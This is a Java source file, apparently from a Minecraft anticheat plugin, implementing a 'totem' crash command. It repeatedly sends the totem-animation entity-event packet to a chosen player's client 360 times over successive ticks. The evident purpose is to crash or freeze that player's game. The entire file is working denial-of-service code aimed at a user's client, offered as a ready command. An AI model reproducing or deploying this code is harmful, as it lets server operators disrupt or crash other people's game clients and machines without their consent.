package dev.florium.anticheat.commands.impl.crash.impl;

import net.minecraft.network.protocol.game.*;
import net.minecraft.server.level.ServerPlayer;
import org.bukkit.craftbukkit.entity.CraftPlayer;
import org.bukkit.entity.Player;
import dev.florium.anticheat.FloriumAC;
import dev.florium.anticheat.platform.PlatformScheduler;
import dev.florium.anticheat.commands.arguments.ArgumentSchema;
import dev.florium.anticheat.commands.arguments.ParsedArguments;
import dev.florium.anticheat.commands.impl.crash.ICrash;

public class TotemCrash implements ICrash {
    @Override
    public ArgumentSchema arguments() {
        return ArgumentSchema.empty();
    }

    @Override
    public void process(Player target, ParsedArguments args) {
        ServerPlayer player = ((CraftPlayer)target).getHandle();

        ClientboundEntityEventPacket govno = new ClientboundEntityEventPacket(player, (byte) 35);
        for (int i = 0; i < 360; i++) {
            PlatformScheduler.runEntityLater(FloriumAC.getInstance(), target, () -> {
                if (player == null) return;
                player.connection.send(govno);
            }, i);
        }
    }

    @Override
    public String name() {
        return "totem";
    }
}
